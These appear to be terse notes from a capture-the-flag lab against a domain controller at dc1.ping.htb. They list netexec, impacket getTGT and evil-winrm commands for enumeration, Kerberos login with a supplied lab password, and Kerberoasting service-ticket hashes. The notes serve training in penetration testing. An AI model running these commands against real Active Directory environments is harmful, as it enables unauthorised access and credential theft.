1. enum
nxc smb dc1.ping.htb --generate-hosts-file hosts

nxc smb dc1.ping.htb --generate-krb5-file krb5.conf

// time skew error KRB_AP_ERR_SKEW 
ntpdate dc1.ping.htb

// -k is use kerberos auth
nxc smb dc1.ping.htb -u c.roberts -p AssumedBreach123 -k

// reffer to win secure book
getTGT.py ping.htb/c.roberts:AssumedBreach123

// check enum winrm
KRB5CCNAME=c.roberts.ccache evil-winrm-py -i dc1.ping.htb -k

// known what https://www.ibm.com/think/topics/kerberoasting
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --kerberoast kerberoastLDAP